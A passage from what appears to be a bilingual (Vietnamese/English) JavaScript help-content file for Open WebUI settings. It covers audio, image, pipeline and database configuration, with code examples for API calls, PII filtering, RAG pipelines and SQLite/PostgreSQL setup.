const branding = await fetch(\`/api/branding/\${tenant}\`);

// Apply branding
document.title = branding.app_title;
document.getElementById('logo').src = branding.logo_url;
document.documentElement.style.setProperty('--primary', branding.primary_color);
\`\`\`

3. **CDN for logos:**
- Store logos in S3/MinIO
- URL: https://cdn.example.com/logos/{tenant_id}.png
- Fast, scalable

**Result:**
✅ Each tenant sees their brand
✅ Single codebase, multiple brands
✅ Easy to onboard new tenants`
						}
					]
				}
			]
		},
		audio: {
			title: '🎙️ Audio',
			description: 'Text-to-Speech (TTS) và Speech-to-Text (STT) configuration',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Audio features cho phép giao tiếp bằng voice thay vì typing.

**Features:**
1. **Speech-to-Text (STT):**
   - User nói → AI transcribes → text input
   - Use case: Hands-free, fast input

2. **Text-to-Speech (TTS):**
   - AI response → voice output
   - Use case: Accessibility, multitasking

**Popular Providers:**
- OpenAI (Whisper STT, TTS)
- Google Cloud (Speech-to-Text, Text-to-Speech)
- Azure (Cognitive Services)
- Local (Whisper.cpp, Piper TTS)`
				},
				{
					title: '🎤 Speech-to-Text (STT)',
					items: [
						{
							name: 'OpenAI Whisper (Cloud)',
							desc: `**Setup:**
- API Key: From platform.openai.com
- Endpoint: https://api.openai.com/v1/audio/transcriptions
- Cost: $0.006/minute ($0.36/hour)

**Models:**
- whisper-1: Latest, best accuracy

**Features:**
✅ Multi-language (100+ languages)
✅ Auto language detection
✅ Punctuation & formatting
✅ Timestamps (for subtitles)
✅ Very accurate (WER < 5%)

**Quality by Language:**
- English: ★★★★★ (best)
- Vietnamese: ★★★★☆ (good, some accent issues)
- Chinese: ★★★★★
- Japanese: ★★★★☆

**Example Request:**
\`\`\`bash
curl https://api.openai.com/v1/audio/transcriptions \\
  -H "Authorization: Bearer $OPENAI_KEY" \\
  -F file=@audio.mp3 \\
  -F model=whisper-1 \\
  -F language=vi
\`\`\``
						},
						{
							name: 'Whisper.cpp (Local, Free)',
							desc: `**Setup:**
- Clone: https://github.com/ggerganov/whisper.cpp
- Compile: make
- Download model: bash ./models/download-ggml-model.sh base

**Models:**
- tiny: 75 MB, fast, accuracy 70%
- base: 142 MB, balanced, accuracy 80%
- small: 466 MB, good, accuracy 85%
- medium: 1.5 GB, very good, accuracy 90%
- large: 2.9 GB, best, accuracy 95%

**Pros:**
✅ Free, no API costs
✅ Privacy (runs locally)
✅ Offline support

**Cons:**
❌ Slower than cloud (5-10x)
❌ Needs GPU for real-time (CPU too slow)
❌ Lower accuracy than cloud Whisper

**Performance:**
- CPU (16 cores): 5-10x realtime (slow)
- GPU (RTX 3090): 0.5x realtime (fast enough)

**Recommended:**
- Development: Local Whisper (free)
- Production: Cloud Whisper (faster, more accurate)`
						},
						{
							name: 'Audio Input Settings',
							desc: `**Microphone Selection:**
- Default: System default mic
- Custom: Select from dropdown (USB mic, headset, etc.)

**Audio Quality:**
- Sample rate: 16kHz (Whisper optimized)
- Channels: Mono (stereo unnecessary, wastes bandwidth)
- Format: WAV, MP3, M4A, WebM

**Noise Reduction:**
- Enable: Yes (recommended for office)
- Algorithm: WebRTC (browser built-in)
- Removes: Keyboard typing, mouse clicks, background chatter

**Voice Activity Detection (VAD):**
- Auto-stop recording khi user im lặng > 2s
- Prevents: Accidental long recordings
- Saves: API costs (don't send silence)`
						}
					]
				},
				{
					title: '🔊 Text-to-Speech (TTS)',
					items: [
						{
							name: 'OpenAI TTS',
							desc: `**Setup:**
- API Key: platform.openai.com
- Endpoint: https://api.openai.com/v1/audio/speech
- Cost: $15/1M characters ($0.015/1K chars)

**Voices:**
- alloy: Neutral, professional (male-ish)
- echo: Deep, authoritative (male)
- fable: Warm, storytelling (male)
- onyx: Deep, bass (male)
- nova: Friendly, energetic (female)
- shimmer: Soft, pleasant (female)

**Models:**
- tts-1: Fast, standard quality, $15/1M chars
- tts-1-hd: Slower, high quality, $30/1M chars

**Quality:**
✅ Very natural (sounds human)
✅ Proper intonation, emotion
✅ Multi-language support
✅ Fast generation (< 2s for 1000 chars)

**Vietnamese Quality:**
★★★☆☆ (acceptable, some tones incorrect)

**Example:**
\`\`\`python
response = openai.audio.speech.create(
    model="tts-1",
    voice="nova",
    input="Xin chào, tôi là trợ lý AI của HBC"
)
response.stream_to_file("output.mp3")
\`\`\``
						},
						{
							name: 'Piper TTS (Local, Free)',
							desc: `**Setup:**
- Docker: ghcr.io/rhasspy/piper
- Download voices: https://github.com/rhasspy/piper/releases
- Vietnamese voice: vi_VN-vais-medium

**Quality:**
- English: ★★★★☆ (good, slightly robotic)
- Vietnamese: ★★☆☆☆ (poor, monotone)

**Pros:**
✅ Free, unlimited
✅ Privacy (local)
✅ Offline

**Cons:**
❌ Quality lower than OpenAI
❌ Vietnamese support weak
❌ Needs custom voices for each language

**Performance:**
- CPU: 0.5x realtime (usable)
- GPU: Not needed (CPU fast enough)

**Recommended:**
- Development: Piper (free)
- Production (English): Piper (good enough)
- Production (Vietnamese): OpenAI (better quality)`
						},
						{
							name: 'TTS Settings',
							desc: `**Speaking Rate:**
- 0.5x: Very slow (elderly, hearing impaired)
- 0.75x: Slow (learning, non-native speakers)
- 1.0x: Normal (default)
- 1.25x: Fast (time-saving)
- 1.5x: Very fast (speed readers)

**Pitch:**
- -20%: Lower pitch (more authoritative)
- 0%: Normal (default)
- +20%: Higher pitch (friendlier)

**Auto-play:**
- Enabled: AI response plays immediately (hands-free)
- Disabled: User clicks "Play" button (more control)

**Recommended:**
- Customer support: Auto-play ON, rate 1.0x, normal pitch
- Documentation: Auto-play OFF (user controls when to listen)
- Accessibility: Rate 0.75x, higher pitch (easier to hear)`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Hands-free Chat (Driving)',
							desc: `**Scenario:**
User đang lái xe, cần hỏi AI nhưng không thể nhìn màn hình hoặc gõ.

**Configuration:**
- STT: OpenAI Whisper (cloud, accurate)
- TTS: OpenAI TTS, voice "nova" (clear, friendly)
- Auto-play: Enabled
- Rate: 1.0x
- VAD: Enabled (auto-stop when silent)

**User Experience:**
1. User: *Nhấn nút mic* "Tìm quán cà phê gần đây"
2. AI: *Transcribes via Whisper* "Tìm quán cà phê gần đây"
3. AI: *Searches, generates response*
4. AI: *Plays via TTS* "Tôi tìm thấy 3 quán gần bạn: Highlands Coffee 500m, Cộng Cà Phê 1.2km..."
5. User: *Nghe, không cần nhìn màn hình*

**Safety:**
✅ Eyes on road (không nhìn phone)
✅ Hands on wheel (không cần gõ)
✅ Voice-only interaction`
						},
						{
							name: 'Use Case 2: Accessibility (Visually Impaired)',
							desc: `**Scenario:**
User khiếm thị, cần TTS để "đọc" AI responses.

**Configuration:**
- STT: OpenAI Whisper
- TTS: OpenAI TTS-HD (high quality, clearer)
- Auto-play: Enabled (automatic)
- Rate: 0.75x (slower, easier to follow)
- Pitch: +10% (easier to hear)

**User Experience:**
1. User: "Đọc email mới nhất"
2. AI: *TTS plays* "Email từ Nguyễn Văn A, tiêu đề: Báo cáo tháng 3..."
3. User: "Trả lời: Cảm ơn báo cáo"
4. AI: *TTS confirms* "Tôi đã gửi reply..."

**Benefits:**
✅ Full AI access (without vision)
✅ Slower speech (easier comprehension)
✅ Independent usage`
						},
						{
							name: 'Use Case 3: Language Learning',
							desc: `**Scenario:**
Vietnamese user học tiếng Anh, muốn nghe AI phát âm chuẩn.

**Configuration:**
- STT: OpenAI Whisper (detects English pronunciation errors)
- TTS: OpenAI TTS, voice "echo" (clear pronunciation)
- Auto-play: Enabled
- Rate: 0.75x (slow, for learning)

**User Experience:**
1. User: *Speaks* "How do you say 'Xin chào' in English?"
2. AI: *TTS plays slowly* "You say 'Hello' (heh-low)"
3. User: *Repeats* "Hello"
4. AI: *Analyzes pronunciation via STT* "Good! Your pronunciation is 85% accurate. Try emphasizing the 'H' sound more."

**Benefits:**
✅ Hear correct pronunciation
✅ Practice speaking
✅ Get feedback on pronunciation`
						}
					]
				}
			]
		},
		images: {
			title: '🖼️ Images',
			description: 'Image generation (DALL-E, Stable Diffusion) và image analysis (GPT-4V)',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Image features trong AI:

**1. Image Generation (Text-to-Image):**
- User mô tả → AI tạo hình
- Use case: Marketing visuals, product mockups, illustrations

**2. Image Analysis (Vision):**
- User upload hình → AI mô tả, trả lời câu hỏi
- Use case: OCR, object detection, image search

**Popular Providers:**
- OpenAI (DALL-E 3 generation, GPT-4V analysis)
- Stability AI (Stable Diffusion)
- Google (Imagen, Gemini Vision)
- Local (Stable Diffusion WebUI, LLaVA)`
				},
				{
					title: '🎨 Image Generation',
					items: [
						{
							name: 'DALL-E 3 (OpenAI)',
							desc: `**Setup:**
- API Key: platform.openai.com
- Endpoint: https://api.openai.com/v1/images/generations
- Cost: $0.04/image (1024x1024), $0.08/image (1024x1792)

**Sizes:**
- 1024x1024: Square (default)
- 1024x1792: Portrait
- 1792x1024: Landscape

**Quality:**
- standard: Fast, $0.04
- hd: Better detail, $0.08

**Style:**
- vivid: Hyper-real, dramatic (default)
- natural: Photo-realistic, subtle

**Strengths:**
✅ Best text rendering (can write words in images)
✅ Understands complex prompts
✅ Consistent style
✅ Safe (strong content filtering)

**Weaknesses:**
❌ Expensive ($0.04-0.08/image)
❌ Slow (20-30s/image)
❌ Strict content policy (blocks many prompts)

**Example:**
\`\`\`python
response = openai.images.generate(
    model="dall-e-3",
    prompt="A professional logo for HBC Group, blue and orange colors, modern minimalist style",
    size="1024x1024",
    quality="hd",
    style="vivid",
    n=1
)
image_url = response.data[0].url
\`\`\``
						},
						{
							name: 'Stable Diffusion (Local)',
							desc: `**Setup:**
- Install: Automatic1111 WebUI or ComfyUI
- Download model: Stable Diffusion XL (6.9 GB)
- GPU: RTX 3060 12GB minimum (16GB+ recommended)

**Models:**
- SD 1.5: 4 GB, fast, lower quality
- SD 2.1: 5 GB, better quality
- SDXL: 6.9 GB, best quality, slower

**Features:**
✅ Free, unlimited generations
✅ Full control (LoRA, ControlNet, inpainting)
✅ No content restrictions
✅ Privacy (local)

**Cons:**
❌ Needs powerful GPU
❌ Setup complex (technical)
❌ Worse at text rendering than DALL-E
❌ Prompt engineering required (more trial & error)

**Performance:**
- RTX 3060 12GB: 20s/image (SDXL)
- RTX 4090: 5s/image
- CPU: 5-10 minutes/image (unusable)

**Recommended:**
- Development: Local SD (free, experiment)
- Production (high quality): DALL-E 3
- Production (bulk generation): Local SD (cost-effective)`
						},
						{
							name: 'Prompt Engineering Tips',
							desc: `**Good Prompts = Better Images**

**Structure:**
[Subject] + [Style] + [Details] + [Lighting] + [Quality]

**Example:**
❌ Bad: "A cat"
✅ Good: "A fluffy orange cat sitting on a wooden table, oil painting style, warm lighting, detailed fur texture, 4K quality"

**Keywords that work:**
- Quality: 4K, 8K, highly detailed, ultra-realistic
- Style: oil painting, watercolor, digital art, photorealistic
- Lighting: soft lighting, dramatic lighting, golden hour
- Mood: cheerful, mysterious, calm, energetic

**Negative Prompts (what to avoid):**
- blurry, low quality, ugly, distorted, extra limbs

**Vietnamese Prompts:**
DALL-E 3: ✅ Supports Vietnamese
Stable Diffusion: ❌ English only (translate first)

**Example (Vietnamese → English):**
❌ "Một con mèo cam ngồi trên bàn gỗ"
✅ "A fluffy orange cat sitting on a wooden table, oil painting style, warm lighting, detailed fur texture, 4K quality"`
						}
					]
				},
				{
					title: '👁️ Image Analysis (Vision)',
					items: [
						{
							name: 'GPT-4 Vision (OpenAI)',
							desc: `**Setup:**
- Model: gpt-4-turbo, gpt-4o (both have vision)
- API: Same as chat, just add image input
- Cost: $10/1M tokens (~$0.01/image analysis)

**Features:**
✅ OCR (extract text from images)
✅ Object detection (identify objects, count them)
✅ Scene understanding (describe what's happening)
✅ Visual Q&A (answer questions about image)

**Example:**
\`\`\`python
response = openai.chat.completions.create(
    model="gpt-4o",
    messages=[
        {
            "role": "user",
            "content": [
                {"type": "text", "text": "What's in this image?"},
                {"type": "image_url", "image_url": {"url": "https://..."}}
            ]
        }
    ]
)
\`\`\`

**Use Cases:**
1. **OCR:** Extract text from scanned documents
2. **Product analysis:** Identify brand, model from photo
3. **Medical:** Analyze X-rays (with doctor oversight!)
4. **Quality control:** Detect defects in products`
						},
						{
							name: 'LLaVA (Local Vision Model)',
							desc: `**Setup:**
- Model: LLaVA 1.6 (7B or 13B parameters)
- Download: Ollama (ollama pull llava)
- GPU: 16 GB VRAM (for 13B model)

**Quality:**
- English: ★★★★☆ (good, slightly worse than GPT-4V)
- Vietnamese: ★★☆☆☆ (poor, English-trained)

**Pros:**
✅ Free, local
✅ Privacy (images stay local)
✅ Offline

**Cons:**
❌ Slower than cloud (10-20s vs 2-5s)
❌ Lower accuracy
❌ Needs powerful GPU
❌ Vietnamese weak

**Recommended:**
- Development: LLaVA (free)
- Production: GPT-4V (better quality, faster)`
						},
						{
							name: 'Image Upload Settings',
							desc: `**Allowed Formats:**
- JPEG/JPG: Photos (lossy compression)
- PNG: Screenshots, graphics (lossless)
- WebP: Modern format (smaller size)
- GIF: Animations (first frame analyzed only)

**Size Limits:**
- Max file size: 20 MB (API limit)
- Max resolution: 4096x4096 (GPT-4V)
- Recommended: < 2 MB, 1024x1024 (faster upload)

**Auto-resize:**
- Enable: Yes (resize to 1024x1024 before upload)
- Saves: Upload time, API cost
- Quality: Minimal loss (downsampling)

**Privacy:**
- Store: Temporary (deleted after 24h)
- Sharing: Images NOT used for training (OpenAI policy)
- Logging: URLs logged (for debugging), not content`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Marketing Visual Generation',
							desc: `**Scenario:**
Marketing team cần tạo banner quảng cáo cho sản phẩm mới (HBC Coffee).

**Workflow:**
1. User: "Generate a banner for HBC Coffee, modern style, blue and orange colors, 1792x1024"
2. AI (DALL-E 3):
   - Generates image: Coffee cup with HBC logo, modern gradient background
   - Text overlay: "HBC Coffee - Taste the Innovation"
3. User reviews, requests changes: "Make background darker, add steam from coffee"
4. AI regenerates with adjustments
5. Final image exported, used in ads

**Configuration:**
- Model: DALL-E 3
- Size: 1792x1024 (landscape banner)
- Quality: HD ($0.08/image)
- Style: Vivid

**Cost:**
- 5 iterations x $0.08 = $0.40
- vs hiring designer: $50-200
- **Savings: 99%**`
						},
						{
							name: 'Use Case 2: Document OCR & Data Extraction',
							desc: `**Scenario:**
Accounting team nhận hóa đơn scanned (PDF/image), cần extract data vào Excel.

**Workflow:**
1. Upload invoice image (JPEG)
2. AI (GPT-4V):
   \`\`\`
   "Extract the following from this invoice:
   - Invoice number
   - Date
   - Vendor name
   - Total amount
   - Line items (product, quantity, price)
   Return as JSON"
   \`\`\`
3. AI returns:
   \`\`\`json
   {
       "invoice_number": "INV-2025-001",
       "date": "2025-11-15",
       "vendor": "Office Supplies Co.",
       "total": 1250000,
       "items": [
           {"product": "Paper A4", "qty": 50, "price": 25000}
       ]
   }
   \`\`\`
4. JSON imported into Excel/database

**Benefits:**
✅ No manual typing (saves 10 min/invoice)
✅ Accuracy 95%+ (vs 85% manual)
✅ Scalable (process 1000s/day)`
						},
						{
							name: 'Use Case 3: Product Quality Control',
							desc: `**Scenario:**
Manufacturing plant, camera captures products on conveyor belt. AI detects defects.

**Workflow:**
1. Camera captures product image every 2 seconds
2. Send to GPT-4V:
   \`\`\`
   "Analyze this product image. Check for:
   - Scratches on surface
   - Incorrect label placement
   - Missing components
   - Color defects
   Return defect report."
   \`\`\`
3. AI response:
   - ✅ "No defects detected" → Product passes
   - ❌ "Defect: Scratch detected at top-right corner" → Product rejected
4. Rejected products automatically diverted

**Accuracy:**
- GPT-4V: 92% defect detection
- Human inspector: 88%
- **Combined (AI + human review of flagged items): 99%**

**Cost Savings:**
- 1000 products/day x $0.01/image = $10/day
- vs 2 inspectors x $20/hour x 8 hours = $320/day
- **Savings: $310/day = $113K/year**`
						}
					]
				}
			]
		},
		pipelines: {
			title: '⚙️ Pipelines',
			description: 'Custom data processing pipelines (filter, transform, route)',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Pipelines = middleware cho Open WebUI, xử lý data trước/sau khi đến LLM.

**Pipeline Types:**
1. **Filter Pipeline:**
   - Modify user input/output
   - Use case: PII redaction, profanity filter, translation

2. **Inlet Pipeline:**
   - Pre-process before LLM
   - Use case: Add context, format prompt, inject RAG results

3. **Outlet Pipeline:**
   - Post-process after LLM
   - Use case: Format response, add citations, log

**Architecture:**
\`\`\`
User Input
    ↓
Filter Pipeline (sanitize)
    ↓
Inlet Pipeline (enrich with RAG)
    ↓
LLM (GPT-4)
    ↓
Outlet Pipeline (add citations)
    ↓
User sees response
\`\`\``
				},
				{
					title: '🔧 Pipeline Implementation',
					items: [
						{
							name: 'Filter Pipeline Example',
							desc: `**Use Case:** Remove PII (emails, phone numbers) from user input.

**Code:**
\`\`\`python
# File: custom/webui-custom/pipelines/pii_filter_pipe.py

from typing import Optional
import re

class Pipeline:
    def __init__(self):
        self.name = "PII Filter"

    async def filter(self, body: dict, user: Optional[dict] = None) -> dict:
        """Remove PII from messages"""

        # Get user messages
        messages = body.get("messages", [])

        for msg in messages:
            content = msg.get("content", "")

            # Remove emails
            content = re.sub(r'\\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Z|a-z]{2,}\\b',
                           '[EMAIL_REDACTED]', content)

            # Remove phone numbers (Vietnam format)
            content = re.sub(r'\\b0\\d{9}\\b', '[PHONE_REDACTED]', content)

            # Remove credit card numbers
            content = re.sub(r'\\b\\d{4}[- ]?\\d{4}[- ]?\\d{4}[- ]?\\d{4}\\b',
                           '[CARD_REDACTED]', content)

            msg["content"] = content

        return body
\`\`\`

**Result:**
- User: "My email is john@example.com and phone 0912345678"
- After filter: "My email is [EMAIL_REDACTED] and phone [PHONE_REDACTED]"
- LLM never sees PII → privacy protected`
						},
						{
							name: 'Inlet Pipeline Example',
							desc: `**Use Case:** Add RAG context from company knowledge base before sending to LLM.

**Code:**
\`\`\`python
# File: custom/webui-custom/pipelines/rag_inlet_pipe.py

from typing import Optional
import httpx

class Pipeline:
    def __init__(self):
        self.name = "RAG Inlet"
        self.qdrant_url = "http://qdrant:6333"

    async def inlet(self, body: dict, user: Optional[dict] = None) -> dict:
        """Add RAG context before LLM"""

        # Get last user message
        messages = body.get("messages", [])
        last_msg = messages[-1]["content"]

        # Search Qdrant for relevant docs
        async with httpx.AsyncClient() as client:
            response = await client.post(
                f"{self.qdrant_url}/collections/company_docs/points/search",
                json={
                    "query": last_msg,
                    "limit": 3,
                    "score_threshold": 0.7
                }
            )
            results = response.json()

        # Add context to message
        if results:
            context = "\\n\\n".join([r["payload"]["text"] for r in results])
            enriched_msg = f"""Context from company knowledge base:
{context}

User question: {last_msg}"""
            messages[-1]["content"] = enriched_msg

        return body
\`\`\`

**Result:**
- User: "What is our refund policy?"
- Inlet adds: "Context: [Refund policy from docs]... User question: What is our refund policy?"
- LLM has context → accurate answer`
						},
						{
							name: 'Outlet Pipeline Example',
							desc: `**Use Case:** Add source citations to LLM response.

**Code:**
\`\`\`python
# File: custom/webui-custom/pipelines/citation_outlet_pipe.py

class Pipeline:
    def __init__(self):
        self.name = "Citation Outlet"

    async def outlet(self, body: dict, user: Optional[dict] = None) -> dict:
        """Add citations to response"""

        # Get LLM response
        messages = body.get("messages", [])
        last_response = messages[-1]["content"]

        # Extract sources used (from RAG pipeline)
        sources = body.get("_rag_sources", [])

        if sources:
            # Add citations
            citations = "\\n\\n**Sources:**\\n"
            for i, src in enumerate(sources, 1):
                citations += f"{i}. {src['title']} (p.{src['page']})\\n"

            messages[-1]["content"] = last_response + citations

        return body
\`\`\`

**Result:**
- LLM: "Our refund policy allows returns within 30 days."
- After outlet: "Our refund policy allows returns within 30 days.\\n\\n**Sources:**\\n1. Employee Handbook (p.12)"
- User can verify → trust increased`
						}
					]
				},
				{
					title: '🛠️ Pipeline Development',
					items: [
						{
							name: 'Pipeline File Structure',
							desc: `**Location:**
\`/u01/apps/n9/custom/webui-custom/pipelines/\`

**Naming:**
- Filter: \`*_filter_pipe.py\`
- Inlet: \`*_inlet_pipe.py\`
- Outlet: \`*_outlet_pipe.py\`

**Required Class:**
\`\`\`python
class Pipeline:
    def __init__(self):
        self.name = "My Pipeline"
        # Initialize resources (DB, API clients)

    # For filter pipeline
    async def filter(self, body: dict, user: Optional[dict] = None) -> dict:
        # Modify body
        return body

    # For inlet pipeline
    async def inlet(self, body: dict, user: Optional[dict] = None) -> dict:
        # Add context before LLM
        return body

    # For outlet pipeline
    async def outlet(self, body: dict, user: Optional[dict] = None) -> dict:
        # Modify response after LLM
        return body
\`\`\`

**Body Structure:**
\`\`\`python
{
    "messages": [
        {"role": "user", "content": "Hello"},
        {"role": "assistant", "content": "Hi!"}
    ],
    "model": "gpt-4o",
    "temperature": 0.7,
    # ... other LLM params
}
\`\`\``
						},
						{
							name: 'Pipeline Testing',
							desc: `**Test Locally:**
\`\`\`bash
# 1. Copy pipeline to container
docker cp my_pipeline.py open-webui:/app/backend/open_webui/pipelines/

# 2. Restart Open WebUI
docker compose restart open-webui

# 3. Enable in Admin Settings > Pipelines
# Check "Enable my_pipeline"

# 4. Test in chat
# Send message, check logs
docker logs -f open-webui
\`\`\`

**Debug:**
\`\`\`python
# Add logging
import logging
logger = logging.getLogger(__name__)

async def filter(self, body: dict, user: Optional[dict] = None) -> dict:
    logger.info(f"Pipeline input: {body}")
    # ... process
    logger.info(f"Pipeline output: {body}")
    return body
\`\`\`

**View Logs:**
\`\`\`bash
docker logs -f open-webui | grep "Pipeline"
\`\`\``
						},
						{
							name: 'Pipeline Performance',
							desc: `**Latency:**
- Filter: Should be < 50ms (user waits)
- Inlet: Can be 100-500ms (adding context)
- Outlet: Should be < 100ms (user already got response)

**Best Practices:**
✅ Use async/await (don't block)
✅ Cache external API calls (Redis)
✅ Set timeouts (don't hang forever)
✅ Handle errors gracefully (don't crash)

**Example with timeout:**
\`\`\`python
async def inlet(self, body: dict, user: Optional[dict] = None) -> dict:
    try:
        async with httpx.AsyncClient(timeout=2.0) as client:
            response = await client.get("https://api.example.com/data")
            # ... process
    except httpx.TimeoutException:
        logger.warning("API timeout, skipping enrichment")
        # Continue without enrichment (degrade gracefully)

    return body
\`\`\`

**Monitoring:**
- Track latency per pipeline (Langfuse)
- Alert if > 500ms (slow)
- Track errors (Sentry)`
						}
					]
				},
				{
					title: '📋 Use Cases',
					items: [
						{
							name: 'Use Case 1: Multi-language Translation Pipeline',
							desc: `**Scenario:**
Company has Vietnamese and English users. Auto-translate to preferred language.

**Inlet Pipeline:**
\`\`\`python
async def inlet(self, body: dict, user: Optional[dict] = None) -> dict:
    user_lang = user.get("language", "en")  # From user profile
    messages = body["messages"]
    last_msg = messages[-1]["content"]

    # Detect input language
    detected_lang = detect_language(last_msg)

    # If not in user's preferred language, translate
    if detected_lang != user_lang:
        translated = await translate(last_msg, to=user_lang)
        messages[-1]["content"] = translated

    return body
\`\`\`

**Outlet Pipeline:**
\`\`\`python
async def outlet(self, body: dict, user: Optional[dict] = None) -> dict:
    user_lang = user.get("language", "en")
    messages = body["messages"]
    response = messages[-1]["content"]

    # Translate response back to user's language
    if user_lang != "en":
        translated = await translate(response, to=user_lang)
        messages[-1]["content"] = translated

    return body
\`\`\`

**Result:**
- Vietnamese user types Vietnamese → LLM gets Vietnamese → responds Vietnamese
- English user types English → LLM gets English → responds English
- Seamless multilingual support`
						},
						{
							name: 'Use Case 2: Compliance & Audit Logging',
							desc: `**Scenario:**
Finance company, MUST log all AI interactions for compliance (SOX, GDPR).

**Filter Pipeline (log input):**
\`\`\`python
async def filter(self, body: dict, user: Optional[dict] = None) -> dict:
    # Log to audit database
    await audit_log.insert({
        "user_id": user["id"],
        "timestamp": datetime.utcnow(),
        "action": "user_input",
        "content": body["messages"][-1]["content"],
        "ip_address": user.get("ip"),
        "session_id": body.get("session_id")
    })
    return body
\`\`\`

**Outlet Pipeline (log output):**
\`\`\`python
async def outlet(self, body: dict, user: Optional[dict] = None) -> dict:
    await audit_log.insert({
        "user_id": user["id"],
        "timestamp": datetime.utcnow(),
        "action": "ai_response",
        "content": body["messages"][-1]["content"],
        "model": body.get("model"),
        "session_id": body.get("session_id")
    })
    return body
\`\`\`

**Benefits:**
✅ Full audit trail (who asked what, when)
✅ Compliance ready (regulators can review)
✅ Security (detect misuse, data leaks)
✅ Analytics (most asked questions, popular topics)`
						},
						{
							name: 'Use Case 3: Smart Routing Pipeline',
							desc: `**Scenario:**
Route queries to appropriate model based on complexity.

**Inlet Pipeline:**
\`\`\`python
async def inlet(self, body: dict, user: Optional[dict] = None) -> dict:
    query = body["messages"][-1]["content"]

    # Analyze query complexity
    complexity = analyze_complexity(query)

    # Route to appropriate model
    if complexity == "simple":
        body["model"] = "gpt-4o-mini"  # Fast, cheap
    elif complexity == "medium":
        body["model"] = "gpt-4o"       # Balanced
    elif complexity == "complex":
        body["model"] = "o1-preview"   # Best quality

    return body

def analyze_complexity(query: str) -> str:
    # Simple heuristics
    if len(query) < 50:
        return "simple"
    if "code" in query or "algorithm" in query:
        return "complex"
    if "?" in query and len(query.split()) > 20:
        return "medium"
    return "simple"
\`\`\`

**Result:**
- Simple query ("What time is it?") → gpt-4o-mini ($0.15/1M tokens)
- Complex query ("Write a sorting algorithm") → o1-preview ($15/1M tokens)
- **Cost savings: 80-90%** (most queries are simple)`
						}
					]
				}
			]
		},
		database: {
			title: '🗄️ Database',
			description: 'Database configuration và persistence settings',
			sections: [
				{
					title: '🎯 Mục đích',
					content: `Database trong Open WebUI lưu trữ:

**Data Types:**
1. **User data:**
   - Accounts, profiles, preferences
   - Auth tokens, sessions

2. **Conversation history:**
   - Chat messages (user + AI)
   - Timestamps, metadata

3. **Documents & Knowledge:**
   - Uploaded files
   - RAG collections, embeddings

4. **Configuration:**
   - Models, pipelines, settings
   - API keys (encrypted)

**Default:** SQLite (single-file database)
**Production:** PostgreSQL (scalable, multi-user)`
				},
				{
					title: '💾 SQLite (Default)',
					items: [
						{
							name: 'SQLite Configuration',
							desc: `**File Location:**
\`/app/backend/data/webui.db\`

**Mounted to host:**
\`/u01/apps/n9/data/webui-data/webui.db\`

**Pros:**
✅ Zero setup (automatic)
✅ Single file (easy backup)
✅ Fast for small datasets (< 10K messages)
✅ No external dependencies

**Cons:**
❌ Single-user writes (locks database)
❌ No concurrent writes (multi-user slow)
❌ Max file size ~140 TB (theoretical, impractical > 1 GB)
❌ No built-in replication

**Recommended For:**
- Personal use (1-5 users)
- Development
- Small teams (< 10 users, < 100K messages)

**NOT Recommended For:**
- Production (> 20 users)
- High concurrency (many simultaneous chats)
- Large datasets (> 1 GB database)`
						},
						{
							name: 'SQLite Backup',
							desc: `**Manual Backup:**
\`\`\`bash
# Stop Open WebUI
docker compose stop open-webui

# Copy database
cp /u01/apps/n9/data/webui-data/webui.db \\
   /u01/backups/webui_backup_\$(date +%Y%m%d).db

# Restart
docker compose start open-webui
\`\`\`

**Automated Backup (cron):**
\`\`\`bash
# Add to crontab: backup daily at 2 AM
0 2 * * * docker compose -f /u01/apps/n9/docker-compose.yml stop open-webui && \\
          cp /u01/apps/n9/data/webui-data/webui.db \\
             /u01/backups/webui_\$(date +\\%Y\\%m\\%d).db && \\
          docker compose -f /u01/apps/n9/docker-compose.yml start open-webui
\`\`\`

**Retention:**
- Keep daily backups for 7 days
- Keep weekly backups for 4 weeks
- Keep monthly backups for 12 months`
						},
						{
							name: 'SQLite Performance Tuning',
							desc: `**Pragma Settings:**
\`\`\`sql
-- In SQLite connection
PRAGMA journal_mode = WAL;        -- Write-Ahead Logging (better concurrency)
PRAGMA synchronous = NORMAL;      -- Faster (still safe)
PRAGMA cache_size = -64000;       -- 64 MB cache (faster reads)
PRAGMA temp_store = MEMORY;       -- Temp tables in RAM
\`\`\`

**WAL Mode Benefits:**
✅ Readers don't block writers
✅ Writers don't block readers
✅ Better concurrency (2-3x faster for multi-user)

**Apply in Open WebUI:**
Add to \`backend/open_webui/config.py\`:
\`\`\`python
SQLALCHEMY_DATABASE_URI = "sqlite:///data/webui.db?check_same_thread=False"
SQLALCHEMY_ENGINE_OPTIONS = {
    "connect_args": {
        "check_same_thread": False
    },
    "pool_pre_ping": True,
    "echo": False
}
\`\`\`

**Monitor:**
\`\`\`bash
# Check database size
ls -lh /u01/apps/n9/data/webui-data/webui.db

# Check WAL size (should be < 10% of main DB)
ls -lh /u01/apps/n9/data/webui-data/webui.db-wal
\`\`\``
						}
					]
				},
				{
					title: '🐘 PostgreSQL (Production)',
					items: [
						{
							name: 'PostgreSQL Setup',
							desc: `**When to switch from SQLite:**
- > 20 concurrent users
- > 1 GB database
- Need replication, HA
- Multi-server deployment

**Docker Compose Config:**
\`\`\`yaml
services:
  postgres:
    image: postgres:16-alpine
    environment:
      POSTGRES_DB: openwebui
      POSTGRES_USER: webui
      POSTGRES_PASSWORD: \${POSTGRES_PASSWORD}
    volumes:
      - postgres-data:/var/lib/postgresql/data
    ports:
      - "5432:5432"

  open-webui:
    depends_on:
      - postgres
    environment:
      DATABASE_URL: "postgresql://webui:\${POSTGRES_PASSWORD}@postgres:5432/openwebui"
\`\`\`

**Migrate from SQLite:**
\`\`\`bash
# 1. Export SQLite data
sqlite3 webui.db .dump > webui_dump.sql

# 2. Convert to PostgreSQL syntax
sed 's/AUTOINCREMENT/SERIAL/g' webui_dump.sql > webui_postgres.sql

# 3. Import to PostgreSQL
psql -U webui -d openwebui -f webui_postgres.sql
\`\`\``
						},
						{
							name: 'PostgreSQL Performance',
							desc: `**Connection Pooling:**
\`\`\`python
# In config.py
SQLALCHEMY_ENGINE_OPTIONS = {
    "pool_size": 20,            # Max connections
    "max_overflow": 10,         # Extra connections when pool full
